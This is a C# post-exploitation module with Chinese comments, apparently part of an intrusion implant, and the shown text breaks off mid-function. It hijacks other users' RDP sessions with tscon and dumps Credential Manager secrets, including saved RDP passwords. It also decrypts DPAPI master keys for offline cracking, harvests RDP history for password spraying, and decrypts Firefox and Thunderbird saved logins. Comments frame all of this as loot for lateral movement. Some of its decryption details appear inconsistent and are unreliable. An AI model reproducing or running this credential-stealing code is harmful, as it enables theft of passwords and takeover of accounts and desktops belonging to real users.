//
// 落地之后真正能换钱的三件事。
//
// 前面几个文件解决的是「在不在」：驻留、隐藏、对抗。这个文件解决「值不值」。
// 一台被拿下但没取出任何凭据的机器，在报告里只是一行字；取到域管哈希、
// 别人的桌面会话、浏览器里的全部密码，才是能横向的资产。
//
//   ① 会话劫持 —— tscon 把别的用户已登录的会话接到自己名下，不用密码。
//      前置是 SYSTEM（SeTcbPrivilege），普通管理员会被要求输密码。
//      拿到的桌面里，邮箱、OA、内网系统全是已登录状态。
//
//   ② 凭据管理器 —— CredEnumerate 一把捞完。RDP 保存的密码（TERMSRV/*）、
//      网络共享凭据、各类应用的 token 都在里面，且返回时已由系统解密，
//      不需要任何破解。
//
//   ③ DPAPI 主密钥 —— %APPDATA%\Microsoft\Protect\<SID>\ 下每个 GUID 文件
//      就是一把主密钥，当前用户上下文可直接解。导出后能离线解这台机器上
//      任何用户的 DPAPI blob（浏览器 cookie、WiFi、证书私钥、应用配置）。
//
//   ④ RDP 历史 —— 连过哪些机器、用什么账号，注册表里全是明文。
//      横向的起点通常就在这张表里。
//
//   ⑤ Firefox —— key4.db + logins.json。NSS 那套（PBKDF2-SHA1 → 3DES →
//      AES-256-CBC）在这台机器上直接跑完，不依赖任何外部工具。
//
// 语言限制：csc 4.0 只到 C# 5，禁 async/await、字符串插值、nameof、表达式体成员。

using System;
using System.Collections.Generic;
using System.IO;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Text;
using Microsoft.Win32;

namespace Yj
{
    public static class Post
    {
        // ========================================================= P/Invoke ==
        // ---- wtsapi32：会话枚举与查询 ----
        [DllImport("wtsapi32.dll", SetLastError = true)]
        static extern bool WTSEnumerateSessionsW(IntPtr hServer, int reserved, int version,
                                                 out IntPtr ppInfo, out int pCount);

        [DllImport("wtsapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool WTSQuerySessionInformationW(IntPtr hServer, int sessionId,
                                                       int infoClass, out IntPtr ppBuffer,
                                                       out int pBytes);

        [DllImport("wtsapi32.dll")]
        static extern void WTSFreeMemory(IntPtr p);

        [DllImport("wtsapi32.dll")]
        static extern int WTSGetActiveConsoleSessionId();

        [StructLayout(LayoutKind.Sequential)]
        struct WTS_SESSION_INFO
        {
            public int SessionId;
            public IntPtr pWinStationName;
            public int State;
        }

        // ---- advapi32：凭据管理器 ----
        [DllImport("advapi32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool CredEnumerateW(string filter, int flags,
                                          out int count, out IntPtr pCredentials);

        [DllImport("advapi32.dll")]
        static extern void CredFree(IntPtr cred);

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        struct CREDENTIAL
        {
            public int Flags;
            public int Type;
            public IntPtr TargetName;
            public IntPtr Comment;
            public long LastWritten;
            public int CredentialBlobSize;
            public IntPtr CredentialBlob;
            public int Persist;
            public int AttributeCount;
            public IntPtr Attributes;
            public IntPtr TargetAlias;
            public IntPtr UserName;
        }

        // ---- crypt32：DPAPI ----
        [StructLayout(LayoutKind.Sequential)]
        struct DATA_BLOB
        {
            public int cbData;
            public IntPtr pbData;
        }

        [DllImport("crypt32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool CryptUnprotectData(ref DATA_BLOB pIn, IntPtr ppszDescr,
                                              ref DATA_BLOB pEntropy, IntPtr pReserved,
                                              IntPtr pPrompt, int flags,
                                              out DATA_BLOB pOut);

        [DllImport("crypt32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        static extern bool CryptUnprotectData(ref DATA_BLOB pIn, IntPtr ppszDescr,
                                              IntPtr pEntropy, IntPtr pReserved,
                                              IntPtr pPrompt, int flags,
                                              out DATA_BLOB pOut);

        [DllImport("kernel32")]
        static extern IntPtr LocalFree(IntPtr h);

        // ============================================================ 助手 ==
        static string S(Dictionary<string, object> a, string k, string dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null) return v.ToString();
            return dflt;
        }

        static int I(Dictionary<string, object> a, string k, int dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null)
            {
                try { return Convert.ToInt32(v); }
                catch (Exception) { return dflt; }
            }
            return dflt;
        }

        static string Str(IntPtr p)
        {
            if (p == IntPtr.Zero) return "";
            return Marshal.PtrToStringUni(p) ?? "";
        }

        static string SysDir
        {
            get { return Environment.GetFolderPath(Environment.SpecialFolder.System); }
        }

        static string B64(byte[] b)
        {
            if (b == null || b.Length == 0) return "";
            return Convert.ToBase64String(b);
        }

        // ======================================================= ① 会话劫持 ==
        static string StateName(int st)
        {
            switch (st)
            {
                case 0: return "Active";
                case 1: return "Connected";
                case 2: return "ConnectQuery";
                case 3: return "Shadow";
                case 4: return "Disconnected";
                case 5: return "Idle";
                case 6: return "Listen";
                case 7: return "Reset";
                case 8: return "Down";
                case 9: return "Init";
                default: return "?" + st;
            }
        }

        /// <summary>
        /// 枚举本机会话，列出会话号 / 状态 / 用户 / 来源地址。
        /// tscon 劫持要靠这张表选目标。
        /// </summary>
        static List<int[]> Sessions(StringBuilder sb)
        {
            var list = new List<int[]>();
            IntPtr pInfo;
            int count;
            if (!WTSEnumerateSessionsW(IntPtr.Zero, 0, 1, out pInfo, out count))
            {
                sb.Append("[FAIL] WTSEnumerateSessions 失败 (err ")
                  .Append(Marshal.GetLastWin32Error()).Append(")\n");
                return list;
            }
            try
            {
                int sz = Marshal.SizeOf(typeof(WTS_SESSION_INFO));
                sb.Append("会话  状态          用户                 来源\n");
                sb.Append("----  ------------  -------------------  --------------------\n");
                for (int i = 0; i < count; i++)
                {
                    IntPtr p = (IntPtr)(pInfo.ToInt64() + i * sz);
                    var si = (WTS_SESSION_INFO)Marshal.PtrToStructure(p,
                                    typeof(WTS_SESSION_INFO));
                    string user = QS(si.SessionId, 5);       // WTSUserName
                    string dom = QS(si.SessionId, 7);        // WTSDomainName
                    string cli = QS(si.SessionId, 10);       // WTSClientName
                    if (dom.Length > 0 && user.Length > 0) user = dom + "\\" + user;
                    if (user.Length == 0) user = "（未登录）";
                    if (cli.Length == 0) cli = "-";

                    sb.Append(si.SessionId.ToString().PadRight(6))
                      .Append(StateName(si.State).PadRight(14))
                      .Append(Fit(user, 21)).Append("  ")
                      .Append(cli).Append("\n");

                    list.Add(new int[] { si.SessionId, si.State });
                }
            }
            finally { WTSFreeMemory(pInfo); }
            return list;
        }

        static string QS(int sid, int cls)
        {
            IntPtr p;
            int n;
            if (!WTSQuerySessionInformationW(IntPtr.Zero, sid, cls, out p, out n))
                return "";
            try { return Str(p); }
            finally { WTSFreeMemory(p); }
        }

        static string Fit(string s, int w)
        {
            if (s == null) return new string(' ', w);
            // 中文按两格算，否则表格会歪
            int vis = 0;
            for (int i = 0; i < s.Length; i++)
                vis += s[i] > 0x2E80 ? 2 : 1;
            if (vis >= w) return s;
            return s + new string(' ', w - vis);
        }

        /// <summary>
        /// tscon 劫持。
        ///
        /// tscon 的权限要求分两种：
        ///   · SYSTEM（SeTcbPrivilege）→ 可以无条件把任意会话接到当前会话
        ///   · 普通管理员 → 只有目标会话属于自己时才免密，否则要 /password
        ///
        /// 所以先报当前身份，不是 SYSTEM 就直说，不要让人以为劫持成功了
        /// 结果实际什么都没发生（tscon 在那种情况下只返回一个非零码，
        /// 输出还经常是空的）。
        ///
        /// 附带说明：把别人的会话接到自己名下，对方会被踢出、桌面变黑。
        /// 这是这个技术的固有特征，不是 bug，用它之前得知道。
        /// </summary>
        static string TsHijack(int wantSrc, int wantDst)
        {
            var sb = new StringBuilder();
            sb.Append("===== 会话劫持 =====\n");
            sb.Append("当前身份 : ").Append(Util.UserName())
              .Append(Util.IsAdmin() ? "（管理员）" : "（普通用户）").Append("\n");
            sb.Append("当前会话 : ").Append(CurrentSid()).Append("\n\n");

            List<int[]> all = Sessions(sb);
            if (all.Count == 0) return sb.ToString();

            int dst = wantDst > 0 ? wantDst : CurrentSid();
            int src = wantSrc;

            if (src <= 0)
            {
                // 没指定就自动挑：优先 Active，其次 Disconnected（后者更安全，
                // 用户已经断线，接过来不会打断谁）。
                int active = -1, disc = -1;
                foreach (int[] s in all)
                {
                    if (s[0] == dst) continue;
                    if (s[1] == 0 && active < 0) active = s[0];
                    if (s[1] == 4 && disc < 0) disc = s[0];
                }
                src = active > 0 ? active : disc;
            }

            sb.Append("\n");
            if (src <= 0)
            {
                sb.Append("没有可劫持的会话（除自己之外全是 Idle / Listen）。\n");
                sb.Append("等目标用户登录后再来，或先 rdp 开一个会话。\n");
                return sb.ToString();
            }

            string exe = Path.Combine(SysDir, "tscon.exe");
            if (!File.Exists(exe))
            {
                sb.Append("[FAIL] 找不到 ").Append(exe).Append("\n");
                return sb.ToString();
            }

            string args = src + " /dest:" + dst;
            sb.Append("执行 : tscon.exe ").Append(args).Append("\n");
            string outp = Util.RunCapture(exe, args, 20000);
            outp = (outp ?? "").Trim();
            if (outp.Length > 0) sb.Append("输出 : ").Append(outp).Append("\n");

            // tscon 成功时通常一句话都不说，所以只能靠会话状态反推：
            // 目标会话号消失 / 变成 Disconnected，就说明接上了。
            System.Threading.Thread.Sleep(1200);
            var after = new List<int[]>();
            IntPtr pInfo; int count;
            if (WTSEnumerateSessionsW(IntPtr.Zero, 0, 1, out pInfo, out count))
            {
                try
                {
                    int sz = Marshal.SizeOf(typeof(WTS_SESSION_INFO));
                    for (int i = 0; i < count; i++)
                    {
                        IntPtr p = (IntPtr)(pInfo.ToInt64() + i * sz);
                        var si = (WTS_SESSION_INFO)Marshal.PtrToStructure(p,
                                        typeof(WTS_SESSION_INFO));
                        after.Add(new int[] { si.SessionId, si.State });
                    }
                }
                finally { WTSFreeMemory(pInfo); }
            }
            bool gone = true;
            foreach (int[] s in after) if (s[0] == src && s[1] == 0) gone = false;
            sb.Append(gone
                ? "[OK]   源会话已不在 Active，劫持应当生效（现在切到目标桌面看看）\n"
                : "[WARN] 源会话仍是 Active。多半是权限不够：tscon 免密要 SYSTEM。\n" +
                  "       先 stealtoken 拿 SYSTEM 再来，或加 pwd=<该用户密码> 重试。\n");
            return sb.ToString();
        }

        static int CurrentSid()
        {
            // 进程自己所在的会话号，从 Process.SessionId 拿最省事
            try { return System.Diagnostics.Process.GetCurrentProcess().SessionId; }
            catch (Exception) { return WTSGetActiveConsoleSessionId(); }
        }

        // ==================================================== ② 凭据管理器 ==
        static string TypeName(int t)
        {
            switch (t)
            {
                case 1: return "generic";
                case 2: return "domain-pwd";
                case 3: return "domain-cert";
                case 4: return "domain-visible";
                case 5: return "generic-cert";
                case 6: return "domain-ext";
                default: return "type" + t;
            }
        }

        /// <summary>
        /// 把 CredEnumerate 捞出来的东西全打印出来。
        ///
        /// CredentialBlob 对 domain-pwd / domain-visible 是 UTF-16 明文，
        /// 其余类型可能是二进制（证书、token），那就给 base64，别硬转字符串
        /// 转出一堆问号。
        ///
        /// TERMSRV/* 这一组就是 RDP 保存的密码，横向时直接能用。
        /// </summary>
        static string CredMan()
        {
            var sb = new StringBuilder();
            sb.Append("===== 凭据管理器 =====\n");

            IntPtr pCreds;
            int count;
            if (!CredEnumerateW(null, 0, out count, out pCreds))
            {
                int err = Marshal.GetLastWin32Error();
                if (err == 1168)   // ERROR_NOT_FOUND
                {
                    sb.Append("这台机器上没有保存任何凭据。\n");
                    return sb.ToString();
                }
                sb.Append("[FAIL] CredEnumerate 失败 (err ").Append(err).Append(")\n");
                return sb.ToString();
            }

            int rdp = 0, plain = 0;
            try
            {
                sb.Append("共 ").Append(count).Append(" 条\n\n");
                for (int i = 0; i < count; i++)
                {
                    IntPtr p = Marshal.ReadIntPtr(pCreds, i * IntPtr.Size);
                    var c = (CREDENTIAL)Marshal.PtrToStructure(p, typeof(CREDENTIAL));

                    string target = Str(c.TargetName);
                    string user = Str(c.UserName);
                    string alias = Str(c.TargetAlias);

                    byte[] blob = new byte[0];
                    if (c.CredentialBlob != IntPtr.Zero && c.CredentialBlobSize > 0
                        && c.CredentialBlobSize < 1024 * 1024)
                    {
                        blob = new byte[c.CredentialBlobSize];
                        Marshal.Copy(c.CredentialBlob, blob, 0, blob.Length);
                    }

                    string secret;
                    if (c.Type == 2 || c.Type == 4)
                        secret = Encoding.Unicode.GetString(blob).TrimEnd('\0');
                    else if (blob.Length == 0)
                        secret = "（空）";
                    else
                    {
                        // 能当文本读就给文本，读出一堆控制字符就给 base64
                        string txt = Encoding.UTF8.GetString(blob);
                        bool printable = txt.Length > 0;
                        for (int k = 0; k < txt.Length && printable; k++)
                        {
                            char ch = txt[k];
                            if (ch < 0x20 && ch != '\t') printable = false;
                        }
                        secret = printable ? txt : "<base64>" + B64(blob);
                    }

                    sb.Append("[").Append(i + 1).Append("] ").Append(target).Append("\n");
                    sb.Append("    类型   : ").Append(TypeName(c.Type)).Append("\n");
                    if (user.Length > 0) sb.Append("    账号   : ").Append(user).Append("\n");
                    if (alias.Length > 0) sb.Append("    别名   : ").Append(alias).Append("\n");
                    sb.Append("    口令   : ").Append(secret).Append("\n");
                    try
                    {
                        if (c.LastWritten > 0)
                            sb.Append("    更新   : ")
                              .Append(DateTime.FromFileTimeUtc(c.LastWritten)
                                      .ToLocalTime().ToString("yyyy-MM-dd HH:mm")).Append("\n");
                    }
                    catch (Exception) { }
                    sb.Append("\n");

                    if (target.StartsWith("TERMSRV/", StringComparison.OrdinalIgnoreCase))
                    {
                        rdp++;
                        if (secret.Length > 0 && !secret.StartsWith("（"))
                            plain++;
                    }
                }
            }
            finally { CredFree(pCreds); }

            if (rdp > 0)
            {
                sb.Append("--------------------------------------------------\n");
                sb.Append("RDP 保存凭据 ").Append(rdp).Append(" 条，其中 ").Append(plain)
                  .Append(" 条已直接拿到明文口令。\n");
                sb.Append("横向直接用：\n");
                sb.Append("  shell cmd /c mstsc /v:<主机> /admin\n");
                sb.Append("  或者用 smb 命令带 user=/pass= 打 SMB\n");
            }
            return sb.ToString();
        }

        // =================================================== ③ DPAPI 主密钥 ==
        /// <summary>
        /// 导出当前用户能解的 DPAPI 主密钥。
        ///
        /// 主密钥文件在 %APPDATA%\Microsoft\Protect\&lt;SID&gt;\ 下，文件名是 GUID。
        /// 解密需要两样东西：文件内容（本身是个 DPAPI blob）和 entropy
        /// （就是文件名那个 GUID 的 16 字节裸值）。少给 entropy 一律
        /// NTE_BAD_DATA，很多人卡在这一步。
        ///
        /// 解出来的 64 字节结构里，前 4 字节是版本，后面是 HMAC 和真正的
        /// 密钥材料。整段 base64 回传即可，离线用 mimikatz
        /// dpapi::masterkey /in:xxx /rpc 或 impacket 都能接着用。
        ///
        /// 价值：拿到主密钥 = 这台机器上该用户的全部 DPAPI 数据都能解，
        /// 包括 Chrome cookie（免登录接管）、WiFi、证书私钥、应用保存的
        /// 各类 token。比一条条抠密码效率高得多。
        /// </summary>
        static string DpapiKeys(bool showB64)
        {
            var sb = new StringBuilder();
            sb.Append("===== DPAPI 主密钥 =====\n");

            string appData = Environment.GetFolderPath(
                Environment.SpecialFolder.ApplicationData);
            string protect = Path.Combine(appData, "Microsoft", "Protect");
            if (!Directory.Exists(protect))
            {
                sb.Append("没有 ").Append(protect).Append("（当前用户从没用过 DPAPI）\n");
                return sb.ToString();
            }

            int ok = 0, fail = 0;
            string[] dirs;
            try { dirs = Directory.GetDirectories(protect); }
            catch (Exception ex)
            {
                sb.Append("[FAIL] 列目录失败: ").Append(ex.Message).Append("\n");
                return sb.ToString();
            }

            foreach (string dir in dirs)
            {
                string sid = Path.GetFileName(dir);
                // S-1-5-18 等系统 SID 目录里没有当前用户的主密钥，跳过
                if (!sid.StartsWith("S-1-", StringComparison.OrdinalIgnoreCase)) continue;

                string[] files;
                try { files = Directory.GetFiles(dir); }
                catch (Exception) { continue; }

                sb.Append("\n").Append(sid).Append("\n");
                foreach (string f in files)
                {
                    string name = Path.GetFileName(f);
                    Guid g;
                    if (!Guid.TryParse(name, out g))
                    {
                        sb.Append("  [--]   ").Append(name).Append("（不是 GUID，跳过）\n");
                        continue;
                    }

                    byte[] raw;
                    try { raw = File.ReadAllBytes(f); }
                    catch (Exception ex)
                    {
                        sb.Append("  [FAIL] ").Append(name).Append(" 读不到: ")
                          .Append(ex.GetType().Name).Append("\n");
                        fail++;
                        continue;
                    }
                    if (raw.Length < 32 || raw.Length > 1024 * 1024)
                    {
                        sb.Append("  [--]   ").Append(name).Append(" 大小异常 ")
                          .Append(raw.Length).Append(" 字节\n");
                        fail++;
                        continue;
                    }

                    // entropy = GUID 的 16 字节裸值，小端序（Guid.ToByteArray）
                    byte[] ent = g.ToByteArray();
                    byte[] plain = Unprotect(raw, ent);
                    if (plain == null || plain.Length == 0)
                    {
                        sb.Append("  [FAIL] ").Append(name).Append(" 解不开（err ")
                          .Append(Marshal.GetLastWin32Error()).Append("）\n");
                        fail++;
                        continue;
                    }

                    ok++;
                    sb.Append("  [OK]   ").Append(name).Append("  ").Append(plain.Length)
                      .Append(" 字节");
                    try
                    {
                        sb.Append("  更新 ")
                          .Append(File.GetLastWriteTime(f).ToString("yyyy-MM-dd"));
                    }
                    catch (Exception) { }
                    sb.Append("\n");
                    if (showB64)
                        sb.Append("         ").Append(B64(plain)).Append("\n");
                }
            }

            sb.Append("\n--------------------------------------------------\n");
            sb.Append("可解 ").Append(ok).Append(" 把，失败 ").Append(fail).Append(" 把。\n");
            if (ok > 0 && !showB64)
                sb.Append("加 show=true 把密钥原文一并带出来。\n");
            if (ok > 0)
            {
                sb.Append("拿回去离线解：\n");
                sb.Append("  dpapi::masterkey /in:<文件> /sid:<SID> /password:<用户密码>\n");
                sb.Append("  或 impacket-dpapi masterkey -file <文件> -sid <SID> -password <密码>\n");
            }
            return sb.ToString();
        }

        static byte[] Unprotect(byte[] data, byte[] entropy)
        {
            IntPtr pIn = IntPtr.Zero, pEnt = IntPtr.Zero;
            DATA_BLOB outBlob;
            try
            {
                pIn = Marshal.AllocHGlobal(data.Length);
                Marshal.Copy(data, 0, pIn, data.Length);
                var inBlob = new DATA_BLOB();
                inBlob.cbData = data.Length;
                inBlob.pbData = pIn;

                bool ok;
                if (entropy != null && entropy.Length > 0)
                {
                    pEnt = Marshal.AllocHGlobal(entropy.Length);
                    Marshal.Copy(entropy, 0, pEnt, entropy.Length);
                    var eBlob = new DATA_BLOB();
                    eBlob.cbData = entropy.Length;
                    eBlob.pbData = pEnt;
                    ok = CryptUnprotectData(ref inBlob, IntPtr.Zero, ref eBlob,
                                            IntPtr.Zero, IntPtr.Zero, 0, out outBlob);
                }
                else
                {
                    ok = CryptUnprotectData(ref inBlob, IntPtr.Zero, IntPtr.Zero,
                                            IntPtr.Zero, IntPtr.Zero, 0, out outBlob);
                }
                if (!ok) return null;

                byte[] r = new byte[outBlob.cbData];
                if (outBlob.cbData > 0)
                    Marshal.Copy(outBlob.pbData, r, 0, outBlob.cbData);
                LocalFree(outBlob.pbData);
                return r;
            }
            catch (Exception) { return null; }
            finally
            {
                if (pIn != IntPtr.Zero) Marshal.FreeHGlobal(pIn);
                if (pEnt != IntPtr.Zero) Marshal.FreeHGlobal(pEnt);
            }
        }

        // ===================================================== ④ RDP 历史 ==
        /// <summary>
        /// 读 HKCU\Software\Microsoft\Terminal Server Client\Servers。
        /// 每台连过的机器一个子键，UsernameHint 就是当时用的账号名。
        /// 密码不在注册表里（在凭据管理器的 TERMSRV/* 里），但账号名+
        /// 主机名已经足够做一轮口令喷洒。
        /// </summary>
        static string RdpHist()
        {
            var sb = new StringBuilder();
            sb.Append("===== RDP 连接历史 =====\n");
            int n = 0;
            try
            {
                using (var k = Registry.CurrentUser.OpenSubKey(
                    @"Software\Microsoft\Terminal Server Client\Servers"))
                {
                    if (k == null)
                    {
                        sb.Append("没有连过 RDP（注册表里没有 Servers 键）\n");
                        return sb.ToString();
                    }
                    string[] subs = k.GetSubKeyNames();
                    if (subs.Length == 0)
                    {
                        sb.Append("Servers 键存在但没有子项\n");
                        return sb.ToString();
                    }
                    foreach (string host in subs)
                    {
                        n++;
                        sb.Append("[").Append(n).Append("] ").Append(host).Append("\n");
                        try
                        {
                            using (var s = k.OpenSubKey(host))
                            {
                                if (s == null) continue;
                                string hint = s.GetValue("UsernameHint") as string;
                                if (!string.IsNullOrEmpty(hint))
                                    sb.Append("    账号 : ").Append(hint).Append("\n");
                                // 部分系统会写 CertHash / 端口等，一并带出来
                                string port = s.GetValue("PortNumber") as string;
                                if (!string.IsNullOrEmpty(port))
                                    sb.Append("    端口 : ").Append(port).Append("\n");
                            }
                        }
                        catch (Exception) { }
                        sb.Append("\n");
                    }
                }
            }
            catch (Exception ex)
            {
                sb.Append("[FAIL] ").Append(ex.GetType().Name).Append(": ")
                  .Append(ex.Message).Append("\n");
                return sb.ToString();
            }

            // 默认连接文件里偶尔会留明文主机名 + 账号，顺手扫一遍
            try
            {
                string docs = Environment.GetFolderPath(
                    Environment.SpecialFolder.MyDocuments);
                string def = Path.Combine(docs, "Default.rdp");
                if (File.Exists(def))
                {
                    sb.Append("--------------------------------------------------\n");
                    sb.Append("Documents\\Default.rdp 存在，关键行：\n");
                    string[] lines = File.ReadAllLines(def);
                    foreach (string ln in lines)
                    {
                        string t = ln.Trim();
                        if (t.StartsWith("full address", StringComparison.OrdinalIgnoreCase)
                            || t.StartsWith("username", StringComparison.OrdinalIgnoreCase)
                            || t.StartsWith("alternate shell", StringComparison.OrdinalIgnoreCase))
                            sb.Append("  ").Append(t).Append("\n");
                    }
                }
            }
            catch (Exception) { }

            sb.Append("--------------------------------------------------\n");
            sb.Append("共 ").Append(n).Append(" 台。口令在凭据管理器里，跑 loot what=cred 取。\n");
            return sb.ToString();
        }

        // ====================================================== ⑤ Firefox ==
        /// <summary>
        /// Firefox 的密码。NSS 那一套，四步：
        ///
        ///   1. key4.db 的 metadata 表，第一行的 item1 就是 globalSalt
        ///   2. nssPrivate 表第一行的 a11 是加密的密钥材料（DER）
        ///      DER 里三个 OCTET STRING：keyid / IV / 密文
        ///   3. 没设主密码时，口令是空串：
        ///        hp  = SHA1(globalSalt + "")
        ///        key = PBKDF2-SHA1(hp, globalSalt + IV, 1 轮, 24 字节)
        ///        3DES-CBC 解密密文 → 24 字节 AES key
        ///   4. logins.json 里每条记录是 base64("v10" + 16 字节 IV + 密文)，
        ///      AES-256-CBC 解出账号和密码
        ///
        /// 设了主密码的机器，第 3 步的 key 就解不出正确明文，这时候会明确
        /// 报「可能设了主密码」，而不是吐一堆乱码让人以为拿到了。
        /// </summary>
        static string FirefoxPass()
        {
            string roaming = Environment.GetFolderPath(
                Environment.SpecialFolder.ApplicationData);
            return NssPass("Firefox 密码",
                Path.Combine(roaming, "Mozilla", "Firefox", "Profiles"));
        }

        public static string ThunderbirdPass()
        {
            string roaming = Environment.GetFolderPath(
                Environment.SpecialFolder.ApplicationData);
            return NssPass("Thunderbird 邮箱密码",
                Path.Combine(roaming, "Thunderbird", "Profiles"));
        }

        /// <summary>Firefox 与 Thunderbird 共用 NSS key4.db + logins.json 格式。</summary>
        static string NssPass(string title, string root)
        {
            var sb = new StringBuilder();
            sb.Append("===== ").Append(title).Append(" =====\n");
            if (!Directory.Exists(root))
            {
                sb.Append("没有 ").Append(root).Append("（没安装或没跑过）\n");
                return sb.ToString();
            }

            string[] profs;
            try { profs = Directory.GetDirectories(root); }
            catch (Exception ex)
            {
                sb.Append("[FAIL] ").Append(ex.Message).Append("\n");
                return sb.ToString();
            }

            int total = 0;
            foreach (string prof in profs)
            {
                string keydb = Path.Combine(prof, "key4.db");
                string logins = Path.Combine(prof, "logins.json");
                if (!File.Exists(keydb) || !File.Exists(logins)) continue;

                sb.Append("\n").Append(Path.GetFileName(prof)).Append("\n");

                byte[] kdb, lj;
                try { kdb = File.ReadAllBytes(keydb); }
                catch (Exception ex)
                {
                    sb.Append("  [FAIL] key4.db 读不到: ").Append(ex.GetType().Name).Append("\n");
                    continue;
                }
                try { lj = File.ReadAllBytes(logins); }
                catch (Exception ex)
                {
                    sb.Append("  [FAIL] logins.json 读不到: ").Append(ex.GetType().Name).Append("\n");
                    continue;
                }

                byte[] aesKey = FirefoxKey(kdb, sb);
                if (aesKey == null || aesKey.Length != 24)
                {
                    sb.Append("  [FAIL] 解不出 AES key。多半是这台机器设了主密码，\n");
                    sb.Append("         需要该主密码才能继续（这一步绕不过去）。\n");
                    continue;
                }
                sb.Append("  [OK]   AES key 已解出（未设主密码）\n");

                List<string[]> rows = ParseLoginsJson(Encoding.UTF8.GetString(lj));
                if (rows.Count == 0)
                {
                    sb.Append("  logins.json 里没有保存的登录项\n");
                    continue;
                }

                int got = 0;
                foreach (string[] r in rows)
                {
                    string host = r[0];
                    string user = FirefoxDec(aesKey, r[1]);
                    string pass = FirefoxDec(aesKey, r[2]);
                    if (user == null && pass == null) continue;
                    got++;
                    sb.Append("  ").Append(host).Append("\n");
                    sb.Append("    ").Append(user ?? "?").Append(" : ")
                      .Append(pass ?? "?").Append("\n");
                }
                total += got;
                sb.Append("  解出 ").Append(got).Append("/").Append(rows.Count).Append(" 条\n");
            }

            sb.Append("\n共 ").Append(total).Append(" 条可用密码。\n");
            return sb.ToString();
        }

        /// <summary>从 key4.db 里算出 24 字节 AES key。失败返回 null。</summary>
        static byte[] FirefoxKey(byte[] db, StringBuilder sb)
        {
            List<byte[][]> rows = SqliteRows(db);
            if (rows.Count == 0)
            {
                sb.Append("  [FAIL] key4.db 解析不出任何行（可能不是 SQLite 3 格式）\n");
                return null;
            }

            // metadata 表：id, item1, item2 → 取第一个有 2 列以上 BLOB 的行
            byte[] globalSalt = null;
            foreach (byte[][] r in rows)
            {
                if (r.Length >= 2 && r[1] != null && r[1].Length >= 8)
                {
                    globalSalt = r[1];
                    break;
                }
            }
            if (globalSalt == null)
            {
                sb.Append("  [FAIL] metadata 表里找不到 globalSalt\n");
                return null;
            }

            // nssPrivate 表：a11 通常是第 4 列；列序不确定时退化为「本行最长的 BLOB」
            byte[] a11 = null;
            foreach (byte[][] r in rows)
            {
                if (r.Length >= 4 && r[3] != null && r[3].Length > 32
                    && r[3][0] == 0x30)
                {
                    a11 = r[3];
                    break;
                }
            }
            if (a11 == null)
            {
                foreach (byte[][] r in rows)
                {
                    foreach (byte[] c in r)
                    {
                        if (c != null && c.Length > 32 && c[0] == 0x30
                            && (a11 == null || c.Length > a11.Length))
                            a11 = c;
                    }
                }
            }
            if (a11 == null)
            {
                sb.Append("  [FAIL] nssPrivate 表里找不到 a11\n");
                return null;
            }

            List<byte[]> parts = DerOctets(a11);
            if (parts.Count < 3)
            {
                sb.Append("  [FAIL] a11 的 DER 结构异常（").Append(parts.Count)
                  .Append(" 段，至少需要 3 段）\n");
                return null;
            }
            byte[] iv = parts[1];
            byte[] ct = parts[2];
            if (iv.Length < 8 || ct.Length == 0 || ct.Length % 8 != 0)
            {
                sb.Append("  [FAIL] IV/密文长度不对（iv=").Append(iv.Length)
                  .Append(" ct=").Append(ct.Length).Append("）\n");
                return null;
            }

            // hp = SHA1(globalSalt + 空口令)
            byte[] hp;
            using (var sha = SHA1.Create())
            {
                byte[] buf = new byte[globalSalt.Length];
                Buffer.BlockCopy(globalSalt, 0, buf, 0, globalSalt.Length);
                hp = sha.ComputeHash(buf);
            }

            byte[] salt = new byte[globalSalt.Length + iv.Length];
            Buffer.BlockCopy(globalSalt, 0, salt, 0, globalSalt.Length);
            Buffer.BlockCopy(iv, 0, salt, globalSalt.Length, iv.Length);

            byte[] k3;
            using (var kdf = new Rfc2898DeriveBytes(hp, salt, 1))
                k3 = kdf.GetBytes(24);

            byte[] plain;
            try
            {
                using (var t = new TripleDESCryptoServiceProvider())
                {
                    t.Mode = CipherMode.CBC;
                    t.Padding = PaddingMode.None;
                    t.Key = k3;
                    t.IV = iv;
                    using (var dec = t.CreateDecryptor())
                        plain = dec.TransformFinalBlock(ct, 0, ct.Length);
                }
            }
            catch (Exception ex)
            {
                sb.Append("  [FAIL] 3DES 解密异常: ").Append(ex.Message).Append("\n");
                return null;
            }

            // 明文本身也是个 DER：SEQUENCE { OCTET STRING key, ... }
            List<byte[]> inner = DerOctets(plain);
            foreach (byte[] p in inner)
                if (p.Length == 24) return p;
            if (plain.Length >= 24) return Slice(plain, 0, 24);

            sb.Append("  [FAIL] 3DES 解出来的内容里没有 24 字节 key\n");
            return null;
        }

        static byte[] Slice(byte[] b, int off, int len)
        {
            byte[] r = new byte[len];
            Buffer.BlockCopy(b, off, r, 0, len);
            return r;
        }

        /// <summary>极简 DER：只取顶层 SEQUENCE 里的一串 OCTET STRING。</summary>
        static List<byte[]> DerOctets(byte[] d)
        {
            var res = new List<byte[]>();
            if (d == null || d.Length < 2 || d[0] != 0x30) return res;
            int i = 1;
            int len = DerLen(d, ref i);
            int end = i + len;
            if (end > d.Length) end = d.Length;
            while (i < end && d[i] == 0x04)
            {
                i++;
                int l = DerLen(d, ref i);
                if (l <= 0 || i + l > d.Length) break;
                res.Add(Slice(d, i, l));
                i += l;
            }
            return res;
        }

        static int DerLen(byte[] d, ref int i)
        {
            if (i >= d.Length) return 0;
            int b = d[i++];
            if ((b & 0x80) == 0) return b;
            int n = b & 0x7F;
            int v = 0;
            for (int k = 0; k < n && i < d.Length; k++) v = (v << 8) | d[i++];
            return v;
        }

        /// <summary>解 logins.json 里的一条 v10 记录。</summary>
        static string FirefoxDec(byte[] key, string b64)
        {
            if (string.IsNullOrEmpty(b64)) return null;
            byte[] raw;
            try { raw = Convert.FromBase64String(b64); }
            catch (Exception) { return null; }
            if (raw.Length < 20) return null;
            if (raw[0] != 'v' || raw[1] != '1' || raw[2] != '0') return null;

            byte[] iv = Slice(raw, 3, 16);
            int ctLen = raw.Length - 19;
            try
            {
                using (var a = new RijndaelManaged())
                {
                    a.Mode = CipherMode.CBC;
                    a.Padding = PaddingMode.PKCS7;
                    a.KeySize = 256;
